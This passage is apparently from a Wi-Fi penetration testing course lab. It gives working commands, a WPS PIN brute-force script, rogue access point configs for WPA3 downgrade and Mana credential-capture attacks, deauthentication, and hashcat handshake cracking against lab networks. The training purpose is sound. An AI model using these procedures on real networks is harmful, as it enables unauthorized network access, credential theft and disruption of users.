Using `reaver` with the possible PIN didn't work. We can run `wpspin` with the `-A` option to generate all possible PIN combinations for the target BSSID. We can extract only the PINs from the wpspin output using a combination of `grep` and `tr` commands:

```shell
wpspin -A 10:7B:EF:08:A3:B4 | grep -Eo '\b[0-9]{8}\b' | tr '\n' ' '
05661961 22244369 03208205 49610765 12982288 12982288 73426448 18382167 05835355 25812640 49301762 21253102 43630097 29995684 78896550 64869209 49871210 60973764 03540015 92713697 62110198 11323921 16985889 16464995 05141074 16282513 12345670 20172527 46264848 76229909 62327145 10864111 31957199 30432031 71412252 68175542 95661469 95719115 48563710 20854836 43977680 05294176 99956042 35611530 67958146 34259283 94229882 95755212 
```

We then create a simple Bash script to iterate through the list and test each PIN automatically.

```bash
#!/bin/bash

#We add generated PINs into this list
PINS='05661961 22244369 03208205 49610765 12982288 12982288 73426448 18382167 05835355 25812640 49301762 21253102 43630097 29995684 78896550 64869209 49871210 60973764 03540015 92713697 62110198 11323921 16985889 16464995 05141074 16282513 12345670 20172527 46264848 76229909 62327145 10864111 31957199 30432031 71412252 68175542 95661469 95719115 48563710 20854836 43977680 05294176 99956042 35611530 67958146 34259283 94229882 95755212'

for PIN in $PINS
do
    echo Attempting PIN: $PIN
    sudo reaver --max-attempts=1 -l 100 -r 3:45 -i mon0 -b 10:7B:EF:08:A3:B4 -c 1 -p $PIN
done
echo "PIN Guesses Complete"
```

With this script, we execute the same `reaver` command for every PIN in the provided list. While it could be refined or built onto, the basic functionality is as follows:

- For each generated PIN attempted, the script will try the PIN only once, and then wait for 100 seconds if the access point (AP) locks.
- Additionally, after every three attempts, it will pause for 45 seconds.

The script iterates through all the PINs in the list, which can be seen in action in the example below:


```shell
bash pinguess.sh 
Attempting PIN: 05661961

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from 10:7B:EF:08:A3:B4
[+] Received beacon from 10:7B:EF:08:A3:B4
[!] Found packet with bad FCS, skipping...
[+] Associated with 10:7B:EF:08:A3:B4 (ESSID: StarLight-WCD)
[-] Failed to recover WPA key
Attempting PIN: 22244369

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from 10:7B:EF:08:A3:B4
[+] Received beacon from 10:7B:EF:08:A3:B4
[!] Found packet with bad FCS, skipping...
[+] Associated with 10:7B:EF:08:A3:B4 (ESSID: StarLight-WCD)
[-] Failed to recover WPA key
Attempting PIN: <SNIP>

Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from 10:7B:EF:08:A3:B4
[+] Received beacon from 10:7B:EF:08:A3:B4
[!] Found packet with bad FCS, skipping...
[+] Associated with 10:7B:EF:08:A3:B4 (ESSID: StarLight-WCD)
[+] WPS PIN: '<SNIP>'
[+] WPA PSK: '<SNIP>'
[+] AP SSID: 'StarLight-WCD'
Attempting PIN: 49610765
```

As shown in the output, the Bash script successfully discovered the valid WPS PIN.

---

## Moving On

In this section, we exploited WPS to compromise the WPA2 network. In the next section, we will examine methods for testing and attacking a WPA3 network with the goal of compromising it.


# Attacking WPA3 Wi-Fi Network

---

In this section, we will focus on attacking our third target, `StarLight-PRT`. During reconnaissance, we observed that the APs appear to be deployed in an ad‑hoc style, use WPA3 authentication, and that one AP is running in transition mode.

There are three primary approaches to attacking WPA3 networks:

1. Downgrade attack (if the AP is in transition mode)
2. Online brute forcing
3. Collider evil‑twin attack

We can also perform DoS attacks against WPA3 networks, but these should be used only as a last resort and only with the client’s permission.

---

### Enumeration

From the reconnaissance, we know that the AP with BSSID `9C:9A:03:39:BD:7A` is running in `transition` mode and currently has a client connected.

```shell
airodump-ng wlan0mon --essid StarLight-PRT --bssid 9C:9A:03:39:BD:7A -c 1

 CH  4 ][ Elapsed: 0 s ][ 2025-09-26 23:50 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 9C:9A:03:39:BD:7A  -28        2        0    0   1   54   WPA3 CCMP   SAE  StarLight-PRT           

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 9C:9A:03:39:BD:7A  F2:7B:12:97:B2:E8  -29    0 -54      0        1
```

In Wireshark, we can analyze the packet capture and focus our attention on the `Beacon frame` to find the authentication key management types.

![Wireshark capture showing 802.11 Beacon frame for SSID "StarLight-PRT"; RSN info lists PSK and SAE (SHA256) authentication.](images/module-305-024.png)

---

### Performing the Downgrade Attack


To perform a downgrade attack, we create a `hostapd.conf` configuration file with the following content:

```config
# Interface and SSID Configuration
ssid=StarLight-PRT
hw_mode=g
channel=1
interface=wlan1

#WPA2 AP Configuration
wpa=2
wpa_key_mgmt=WPA-PSK

#CCMP for RSN Pairwise Suite and Open System Authentication
rsn_pairwise=CCMP
auth_algs=1

#Fake Key to get half-handshake
wpa_passphrase=FAKEPASSWORD
```

Key parameters in the above configuration file include:

- `SSID`: Set to match the target AP.
- `Channel`: Set to match the target AP.
- `Authentication`: WPA2 (wpa_key_mgmt=WPA-PSK).
- `WPA Passphrase`: A placeholder such as `FAKEPASSWORD` (used to capture the half-handshake).

Next, we spoof the MAC address of the interface that will host the rogue AP (e.g., `wlan1`) to match the target AP's MAC address.

```shell
sudo ifconfig wlan1 down
sudo macchanger -m 9C:9A:03:39:BD:7A wlan1
Current MAC:   02:00:00:00:02:00 (unknown)
Permanent MAC: 02:00:00:00:02:00 (unknown)
New MAC:       9c:9a:03:39:bd:7a (unknown)

sudo ifconfig wlan1 up
```

Subsequently, we begin capturing the handshake data using `airodump-ng`, saving it to a file to capture the half-handshake:

```shell
sudo airodump-ng -c 1 --bssid 9C:9A:03:39:BD:7A wlan0mon -w halfhandshake

 CH  1 ][ Elapsed: 6 s ][ 2025-10-07 11:37 ]

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH 

 9C:9A:03:39:BD:7A  -28   0      187       29    2   1   54   WPA3 CCMP   SAE  

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Pro

 9C:9A:03:39:BD:7A  F2:7B:12:97:B2:E8  -29    1 -54      1       31  EAPOL
```

Finally, we launch our rogue access point using `hostapd` with the previously created configuration file. This command starts the rogue AP, allowing clients to connect and enabling the capture of the half-handshake for subsequent analysis and brute-force attacks.

```shell
hostapd hostapd.conf 
rfkill: Cannot open RFKILL control device
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
wlan1: STA f2:7b:12:97:b2:e8 IEEE 802.11: authenticated
wlan1: STA f2:7b:12:97:b2:e8 IEEE 802.11: associated (aid 1)
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH f2:7b:12:97:b2:e8
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH f2:7b:12:97:b2:e8
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH f2:7b:12:97:b2:e8
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH f2:7b:12:97:b2:e8
```

Once a client connects to the rogue access point, the hostapd output will display: `AP-STA-POSSIBLE-PSK-MISMATCH`. This indicates that the client successfully connected, but the PSK did not match because a placeholder password (e.g., `FAKEPASSWORD`) was used. Despite this mismatch, the half-handshake, comprising `Message 1` and `Message 2`, would be captured and can be utilized for offline brute-force attacks to recover the correct PSK.

We can use `CowPatty` to verify whether the captured handshake is valid. To perform this check, we use the following command, specifying check mode with the `-c` option and providing the capture file with the `-r` option:

```shell
cowpatty -c -r halfhandshake-01.cap 
cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
```

A successful output from CowPatty indicates that the handshake has been captured correctly. We can then use `hcxpcapngtool` to convert the capture file into a hash format compatible with `Hashcat` for offline cracking:

```shell
hcxpcapngtool -o hash halfhandshake-01.cap
hcxpcapngtool 6.2.5 reading from halfhandshake-01.cap...

summary capture file
--------------------
file name................................: halfhandshake-01.cap
version (pcap/cap).......................: 2.4 (very basic format without any additional information)
timestamp minimum (GMT)..................: 07.10.2025 11:36:50
timestamp maximum (GMT)..................: 07.10.2025 11:36:59
used capture interfaces..................: 1
link layer header type...................: DLT_IEEE802_11 (105) very basic format without any additional information about the quality
endianness (capture system)...............: little endian
packets inside...........................: 51
ESSID (total unique).....................: 1
BEACON (total)...........................: 1
BEACON (detected on 2.4 GHz channel).....: 1 
PROBERESPONSE (total)....................: 6
DEAUTHENTICATION (total).................: 3
AUTHENTICATION (total)...................: 6
AUTHENTICATION (OPEN SYSTEM).............: 6
ASSOCIATIONREQUEST (total)...............: 2
ASSOCIATIONREQUEST (PSK).................: 2
WPA encrypted............................: 6
EAPOL messages (total)...................: 23
EAPOL RSN messages.......................: 23
EAPOLTIME gap (measured maximum usec)....: 4162933
EAPOL ANONCE error corrections (NC)......: not detected
REPLAYCOUNT gap (measured maximum).......: 5
EAPOL M1 messages (total)................: 10
EAPOL M2 messages (total)................: 7
EAPOL M3 messages (total)................: 5
EAPOL M4 messages (total)................: 1
EAPOL pairs (total)......................: 28
EAPOL pairs (best).......................: 1
EAPOL pairs written to combi hash file...: 1 (RC checked)
EAPOL M12E2 (challenge)..................: 1

Warning: missing frames!
This dump file does not contain undirected proberequest frames.
An undirected proberequest may contain information about the PSK.
It always happens if the capture file was cleaned or
it could happen if filter options are used during capturing.
That makes it hard to recover the PSK.


session summary
---------------
processed cap files...................: 1
```

We can inspect the hash to verify that it's the expected format.

```shell
cat hash
WPA*02*f7feae9eeba2b1e958a37767df7a9c50*9c9a0339bd7a*f27b1297b2e8*537461724c696768742d505254*d3935720b0f6e6b09bc15e019d3d200c128dc0f83e5ab605a78ec1390eb9b0b5*0103007502010a000000000000000000043f04e674f968e909086c4bea4fe1951065ce9aaeff211b13d5f4c9056e3a4989000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020000*00
```

Finally, to crack the hash, we use the `-m 22000` option in Hashcat, followed by the hash file and the wordlist that we want to use for the brute-force attack.


```shell
hashcat -m 22000 --force hash /opt/wordlist.txt

hashcat (v6.2.5) starting

<SNIP>
Dictionary cache built:
* Filename..: /opt/wordlist.txt
* Passwords.: 14344392
* Bytes.....: 139921507
* Keyspace..: 14344385
* Runtime...: 1 sec


f7feae9eeba2b1e958a37767df7a9c50:9c9a0339bd7a:f27b1297b2e8:StarLight-PRT:<SNIP>
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: hash
Time.Started.....: Tue Oct  7 07:01:34 2025, (0 secs)
Time.Estimated...: Tue Oct  7 07:01:34 2025, (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (wordlist.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#2.........:     1714 H/s (1.29ms) @ Accel:16 Loops:1024 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 10/10 (100.00%)
Rejected.........: 0/10 (0.00%)
Restore.Point....: 0/10 (0.00%)
Restore.Sub.#2...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#2....: asdasasdsad -> asdasdsad

Started: Tue Oct  7 07:01:25 2025
Stopped: Tue Oct  7 07:01:36 2025
```


# Performing Karma & Mana Attack

---

Finally, we’ll attack our last `Clinic‑1` target, `StarLight‑INT`. During reconnaissance, we found the AP is offline (powered down, rebooting, or otherwise unavailable), but a client is still probing for it. 

![Airgraph-ng network graph: client 32:08:BC:A5:BD:02 probed for SSID "StarLight-INT"; device type unknown; one probe, one client shown.](images/module-305-026.png)

In this situation, we can perform a Karma & Mana attack by creating a rogue AP and seeing if the client connects. 

![Diagram of Wi-Fi client sending probe requests for networks; rogue AP replies “That’s me!” to each, impersonating MegaCorp, StarLight, and HackTheBox.](images/module-305-025.png)

Because we can’t determine the exact authentication method the client is probing for, we’ll use a trial‑and‑error approach. We would start a Mana attack configured for WPA authentication first, and if the client does not present a WPA handshake, we will retry using the Mana attack with WPA‑Enterprise authentication.

---

### Performing the Attack


Since in the previous section we changed the MAC of the `wlan1` interface to match the `StarLight-PRT` network, it's recommended to randomize it using `macchanger` before performing the attack to avoid any conflicts.

```shell
sudo macchanger -r wlan1
```

To execute the MANA attack, we create the following configuration file named `hostapd.conf`.

```config
interface=wlan1
driver=nl80211
hw_mode=g
channel=1
ssid=StarLight-INT
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP CCMP
wpa_passphrase=Anything

# Mana Configuration
enable_mana=1
mana_loud=1
```

In this file, we specify many parameters. These parameters can be broken down as follows:

| Item | Description |
| ----------- | ----------- |
| `SSID` | The SSID of the AP we want to set. |
| `Interface` | The interface on which we will be hosting the access point. |
| `Channel` | Configures the access point to operate on the selected Wi-Fi channel. |
| `hw_mode` | The hw_mode parameter in the hostapd configuration file specifies the hardware mode (frequency band) that the access point should operate in. |
| `enable_mana` | Enables MANA mode, which is the KARMA beacon attack. This helps stations discover our access point, making transitions easier and our attack less intrusive. |
| `Mana_loud` |  Sets whether all beacons will be retransmitted to clients. If we want to be stealthy, we can set this to zero. |
| `wpa=2` | Enables WPA2 security for the access point. |
| `wpa_key_mgmt` |  Configures WPA2 with Pre-Shared Key (PSK) authentication. |
| `rsn_pairwise` | Specifies CCMP (AES) as the encryption method for WPA2. |
| `wpa_passphrase` | Sets the WPA2 PSK passphrase to "Anything". |

We can also set the SSID to `Anything` because `hostapd-mana` automatically responds to probe requests from clients, mimicking the SSIDs they are probing for. Since we already know the SSID the client is probing for, we added it in config file. 


We can start the MANA attack with `hostapd-mana` using the following command:

```shell
hostapd-mana  hostapd.conf 
Configuration file: hostapd.coinf
rfkill: Cannot open RFKILL control device
Using interface wlan1 with hwaddr 9c:9a:03:39:bd:7a and ssid "StarLight-INT"
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
MANA - Directed probe request for SSID 'StarLight-INT' from 86:d6:c5:ca:58:5e
wlan1: STA f2:7b:12:97:b2:e8 IEEE 802.11: authenticated
MANA - Directed probe request for SSID 'StarLight-INT' from 86:d6:c5:ca:58:5e
wlan1: STA f2:7b:12:97:b2:e8 IEEE 802.11: authenticated
wlan1: STA f2:7b:12:97:b2:e8 IEEE 802.11: authenticated
```

From the output, we can see that the client attempts to connect to our rogue AP, but there’s no message like `AP-STA-POSSIBLE-PSK-MISMATCH`, indicating that the client isn’t configured to use WPA2 authentication for `StarLight‑INT`. We can now switch the authentication to Enterprise.

To do this, we first need to create the necessary certificates to host our rogue Enterprise AP using the MANA attack. We can execute the following commands to generate the certificates.

```shell
mkdir /opt/certs && cd /opt/certs
openssl genpkey -algorithm RSA -out ca-key.pem
openssl req -new -x509 -keyout ca-key.pem -out ca.pem -days 365 -subj "/C=US/ST=California/L=San Francisco/O=Example/CN=starlight.com" -passout pass:challenge1234
openssl genpkey -algorithm RSA -out server-key.pem
openssl req -new -key server-key.pem -out server-csr.pem -subj "/C=US/ST=California/L=San Francisco/O=Example/CN=starlight.com" -passin pass:challenge1234
openssl x509 -req -in server-csr.pem -CA ca.pem -CAkey ca-key.pem -out server-cert.pem -CAcreateserial -passin pass:challenge1234
```

To get started, we need to create a `hostapd.conf` file with the following content:

```config
# 802.11 Options
interface=wlan1
ssid=StarLight-INT
channel=1
auth_algs=3
wpa_key_mgmt=WPA-EAP
wpa_pairwise=TKIP CCMP
wpa=3
hw_mode=g
ieee8021x=1

# EAP Configuration
eap_server=1
eap_user_file=/opt/certs/hostapd.eap_user

# Certificates
ca_cert=/opt/certs/ca.pem
server_cert=/opt/certs/server-cert.pem
private_key=/opt/certs/server-key.pem
private_key_passwd=whatever

# Mana Configuration
enable_mana=1
mana_loud=1
mana_credout=credentials.creds
mana_eapsuccess=1
mana_wpe=1
```

In this file, we specify many parameters. These parameters can be broken down as follows:

| Item | Description |
| ----------- | ----------- |
| `Interface` | The interface on which we will be hosting the access point. |
| `SSID` | The SSID of the AP we want to set. |
| `Channel 1` | If our interface has the same spoofed MAC address as the target network's BSSID, we need this to be a different channel. If the MAC address of our interface is different, this can be the same channel as the target AP. |
| `eap_user_file` | This is the location of our EAP user file. We will use this file to control the EAP negotiation of any client which connects to our network. Doing so will allow us to downgrade the EAP method correctly in order to retrieve weaker hashes or even plaintext credentials. |
| `enable_mana` | Enables MANA mode, which is the KARMA beacon attack. This will help stations know that our access point exists, making transitions easier and our attack less intrusive. We may still need to employ deauthentication later. |
| `mana_loud` | This option sets whether all beacons will be retransmitted to clients. If we are attempting to be stealthy, we could set this to zero. |
| `mana_credout` | The location where we will store any captured credentials or hashes. |
| `mana_wpe` | Enables EAP credential capture mode, which is what we need in order to receive client credentials. |
| `Certificate Configuration` | We must include the locations of our different SSL certs, which we will generate later. This is due to the cert requirements for the TTLS-PAP and GTC modes, among others. |


Next, to gain refined control over EAP method negotiation between our fake access point and the client, we need to create the `hostapd.eap_user` file referenced in our `hostapd.conf` file for MANA with the following content:

```config
* TTLS,PEAP,TLS,MD5,GTC
"t" TTLS-PAP,GTC,TTLS-CHAP,TTLS-MSCHAP,TTLS-MSCHAPV2,MD5 "challenge1234" [2]
```

Once the configuration is ready, we run the `hostapd-mana` command with the configuration file to start the rogue AP and capture credentials from the client.

```shell
hostapd-mana hostapd.conf 
Configuration file: hostapd.conf
MANA: Captured credentials will be written to file 'credentials.creds'.
rfkill: Cannot open RFKILL control device
Using interface wlan1 with hwaddr 02:00:00:00:02:00 and ssid "StarLight-INT"
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
MANA - Directed probe request for SSID 'StarLight-INT' from 2e:70:67:31:e6:b2
wlan1: STA 2e:70:67:31:e6:b2 IEEE 802.11: authenticated
wlan1: STA 2e:70:67:31:e6:b2 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 2e:70:67:31:e6:b2
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
MANA EAP Identity Phase 0: STAR\<SNIP>
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=21
MANA EAP Identity Phase 1: STAR\<SNIP>
MANA EAP GTC | STAR\\<SNIP>:<SNIP>
```

When capturing traffic with `airodump-ng` (e.g., `airodump-ng wlan0mon -c 1 --essid StarLight-INT -w HTB`) and filtering `EAP` packets, the `Response, Identity` frame reveals the user identity in cleartext (displayed as `DOMAIN\Username`) before authentication completes. This indicates that clients transmit their real user/host identity in plaintext during the initial EAP Identity Response. Exposed identities (domain usernames, domains, or hostnames) can be harvested by passive observers and abused for user enumeration, targeted phishing, or credential guessing attacks. This can be marked as a security finding since it increases the risk of targeted social engineering and brute-force attacks.

![Wireshark capture showing EAP Response Identity packet with captured username value in the Identity field.](images/module-305-027.png)

---

## Next Steps

With this, we conclude the testing for `Clinic-1`. Next, we will turn our attention to the `Clinic-2`, where we will identify misconfigurations against multiple Wi-Fi networks and determine if they can be compromised.


# Reconnaissance and Enumeration

---

We have two in-scope SSIDs for `Clinic-2`: StarLight-BYOD and StarLight-SEC. We will begin reconnaissance and scanning on these networks only. Reconnaissance is a critical phase of a Wi-Fi penetration test. It helps identify each access point’s authentication and encryption methods, allowing us to select the most appropriate attack paths early in the engagement. 

---

### StarLight-BYOD

First, let’s change the mode of our `wlan0` interface into monitor mode using `airmon-ng`.

```shell
airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    183 avahi-daemon
    197 wpa_supplicant
    200 avahi-daemon
    211 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

Once our interface is in monitor mode, we’ll use `airodump-ng` to start scanning and identify the Wi-Fi networks around us. This will give us a list of SSIDs, BSSIDs, channels, and connected clients that we can use for our reconnaissance.

```shell
airodump-ng wlan0mon --essid StarLight-BYOD -c 1

 CH  1 ][ Elapsed: 0 s ][ 2025-10-23 11:16 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 FE:E1:DE:CE:A5:E1  -28   0      142       21    0   1   54   WPA2 TKIP   PSK  StarLight-BYOD

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 FE:E1:DE:CE:A5:E1  02:00:00:00:03:00  -29    2 -54      0       17
```

The output indicates that the target access point is operating in infrastructure (not ad-hoc) mode and has the BSSID `FE:E1:DE:CE:A5`. It is using `WPA2` authentication and has a client associated. Since the network uses WPA2, our next step is to verify whether WPS is enabled.

```shell
airodump-ng wlan0mon --essid StarLight-BYOD -c 1 --wps

 CH  1 ][ Elapsed: 0 s ][ 2025-10-23 11:18 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS    ESSID

 FE:E1:DE:CE:A5:E1  -28   0       16        0    0   1   54   WPA2 TKIP   PSK  0.0    StarLight-BYOD 
```

The `airodump-ng` output reports a WPS value of `0.0`, indicating that WPS is not enabled on the access point. As a result, WPS-based attack vectors are not applicable. We must therefore focus on WPA2-specific techniques, such as handshake capture to brute-forcing and Evil-Twin (rogue AP) attacks.

If we save the `airodump-ng` packet capture with the `-w` option and open the file in Wireshark to inspect the AP’s beacon frame, the beacon indicates Management Frame Protection (MFP / 802.11w) is not enabled. Because the network is WPA2 and MFP is disabled, deauthentication/disassociation and other Denial-of-Service attacks against clients remain possible.


![Wireshark capture showing 802.11 Beacon frame for SSID "StarLight-BYOD"; management frame protection not required or supported.](images/module-305-028.png)

---

### StarLight-SEC

Next, we begin scanning the other in-scope target, `StarLight-SEC`, with `airodump-ng`. 

```shell
airodump-ng wlan0mon -c 1 --essid StarLight-SEC

 CH  1 ][ Elapsed: 12 s ][ 2025-10-23 11:20 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D4:3D:E1:29:D5  -28 100      151        0    0   1   54   WPA3 CCMP   SAE  StarLight-SEC

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
```

The access point’s BSSID is `D8:D4:3D:E1:29`. It is advertising WPA3 authentication and has no clients associated.

If we save the `airodump-ng` packet capture with the `-w` option and open it in Wireshark to inspect the beacon frame, we’ll observe that Management Frame Protection (MFP / 802.11w) is enabled and the AP advertises SAE-only authentication. 

![Wireshark capture showing 802.11 Beacon frame for SSID "StarLight-SEC"; management frame protection required and supported.](images/module-305-030.png)
![Wireshark capture showing 802.11 Beacon frame for SSID "StarLight-SEC" with SAE (SHA256) authentication.](images/module-305-029.png)

As a result, downgrade and half-handshake attacks are not feasible. We must therefore focus on other possible attacks, such as online brute-forcing and collider Evil-Twin (rogue AP) attacks.

---

## Moving On

Now that we’re finished with reconnaissance, we’ll move on to attacking the WPA2 Wi-Fi network and, ultimately, compromising it.


# Attacking WPA2 Wi-Fi Network

---

As noted during the reconnaissance phase, WPS is not enabled on the `StarLight-BYOD` access point. That leaves us with two viable attack paths:

1. Capture a WPA handshake or PMKID and attempt offline cracking of the captured handshake/pmkid.
2. Perform an Evil-Twin (rogue AP) attack to capture credentials or force client reauthentication.

---

### Performing the attack

We begin scanning the target with `airodump-ng`, using the `-w` option to save the packet capture to a file (`HTB-01.cap`).

```shell
airodump-ng wlan0mon -c 1 -w HTB

 CH  1 ][ Elapsed: 24 s ][ 2025-10-21 09:48 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D4:3D:E1:29:D5  -28 100      267        0    0   1   54   WPA3 CCMP   SAE  StarLight-SEC
 FE:E1:DE:CE:A5:E1  -28 100      267       26    1   1   54   WPA2 TKIP   PSK  StarLight-BYOD

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 FE:E1:DE:CE:A5:E1  02:00:00:00:03:00  -29   54 - 5      0       24 
```

Because MFP is disabled on the AP and a client is associated, we can perform a deauthentication with `aireplay-ng` to force reauthentication and capture the WPA handshake.

```shell
aireplay-ng --deauth 3 -a fe:e1:de:ce:a5:e1 wlan0mon
09:48:34  Waiting for beacon frame (BSSID: FE:E1:DE:CE:A5:E1) on channel 1
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
09:48:34  Sending DeAuth (code 7) to broadcast -- BSSID: [FE:E1:DE:CE:A5:E1]
09:48:34  Sending DeAuth (code 7) to broadcast -- BSSID: [FE:E1:DE:CE:A5:E1]
09:48:35  Sending DeAuth (code 7) to broadcast -- BSSID: [FE:E1:DE:CE:A5:E1]
```

We can see the capture of the WPA handshake in the output of `airodump-ng`:

```shell
airodump-ng wlan0mon -c 1 -w HTB
 CH  1 ][ Elapsed: 18 s ][ 2025-10-21 09:48 ][ WPA handshake: FE:E1:DE:CE:A5:E1 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D4:3D:E1:29:D5  -28 100      171        0    0   1   54   WPA3 CCMP   SAE  StarLight-SEC
 FE:E1:DE:CE:A5:E1  -28 100      171       32    0   1   54   WPA2 TKIP   PSK  StarLight-BYOD

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 FE:E1:DE:CE:A5:E1  02:00:00:00:03:00  -29    6 -36      0       33  EAPOL  StarLight-BYOD 
```

Once the handshake is captured, we can convert the captured handshake into a `Hashcat`-compatible format using `hcxpcapngtool` as follows.

```shell
hcxpcapngtool -o hash HTB-01.cap 
hcxpcapngtool 7.0.1-13-g3622fc6 reading from HTB-01.cap...

summary capture file
--------------------
file name................................: HTB-01.cap
version (pcap/cap).......................: 2.4 (very basic format without any additional information)
timestamp minimum (timestamp)............: 21.10.2025 09:52:12 (1761040332)
timestamp maximum (timestamp)............: 21.10.2025 09:52:24 (1761040344)
duration of the dump tool (seconds)......: 12
used capture interfaces..................: 1
link layer header type...................: DLT_IEEE802_11 (105) very basic format without any additional information about the quality
endianness (capture system)..............: little endian
packets inside...........................: 800
ESSID (total unique).....................: 2
BEACON (total)...........................: 2
BEACON on 2.4 GHz channel (from IE_TAG)..: 1 
PROBEREQUEST (undirected)................: 6
PROBERESPONSE (total)....................: 9
DEAUTHENTICATION (total).................: 768
AUTHENTICATION (total)...................: 4
AUTHENTICATION (OPEN SYSTEM).............: 4
ASSOCIATIONREQUEST (total)...............: 1
ASSOCIATIONREQUEST (PSK).................: 1
WPA encrypted............................: 5
EAPOL messages (total)...................: 4
EAPOL RSN messages.......................: 4
EAPOLTIME gap (measured maximum msec)....: 0
EAPOL ANONCE error corrections (NC)......: not detected
EAPOL M1 messages (total)................: 1
EAPOL M2 messages (total)................: 1
EAPOL M3 messages (total)................: 1
EAPOL M4 messages (total)................: 1
EAPOL M4 messages (zeroed NONCE).........: 1
EAPOL pairs (total)......................: 2
EAPOL pairs (best).......................: 1
EAPOL pairs written to 22000 hash file...: 1 (RC checked)
EAPOL M32E2 (authorized - ANONCE from M3): 1

session summary
---------------
processed cap files...................: 1
```

We can inspect the hash to verify that it's the expected format.

```shell
cat hash
WPA*02*c38b3838fe073a8a8a6bf98700aab96d*fee1decea5e1*020000000300*537461724c696768742d42594f44*4f01c3df7bd5e48732024208f041fb926b7bf308264c3b4b65afa5d942eb792f*0103007502010900000000000000000001b37606430afb92adb61a951dbf6ad4b8e0d6d6d4474f8b334633bf6daab5b962000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac020100000fac020100000fac020000*82
```

We start an offline brute-force/wordlist attack with `hashcat` and use a ruleset such as `OneRuleToRuleThemAll` alongside a wordlist to improve our cracking chances.

```shell
hashcat -m 22000 -r /opt/OneRuleToRuleThemAll.rule --force hash /opt/wordlist.txt
hashcat (v6.2.5) starting

You have enabled --force to bypass dangerous warnings and errors!
This can hide serious problems and should only be done when debugging.
Do not report hashcat issues encountered when using --force.

OpenCL API (OpenCL 2.0 pocl 1.8  Linux, None+Asserts, RELOC, LLVM 11.1.0, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
=====================================================================================================================================
* Device #1: pthread-AMD EPYC 7302P 16-Core Processor, 1437/2939 MB (512 MB allocatable), 4MCU

Minimum password length supported by kernel: 8
Maximum password length supported by kernel: 63

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 52000

Optimizers applied:
* Zero-Byte
* Single-Hash
* Single-Salt
* Slow-Hash-SIMD-LOOP

Watchdog: Temperature abort trigger set to 90c

Initializing backend runtime for device #1. Please be patient...
```

If hashcat reports `exhausted`, then the wordlist/ruleset was not sufficient and did not find the password.

```shell
Session..........: hashcat                                
Status...........: Exhausted
Hash.Mode........: 22000 (WPA-PBKDF2-PMKID+EAPOL)
Hash.Target......: hash
Time.Started.....: Tue Oct 21 10:01:41 2025, (10 mins, 2 secs)
Time.Estimated...: Tue Oct 21 10:11:43 2025, (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/opt/wordlist.txt2)
Guess.Mod........: Rules (/opt/OneRuleToRuleThemAll.rule)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:      539 H/s (0.55ms) @ Accel:64 Loops:512 Thr:1 Vec:8
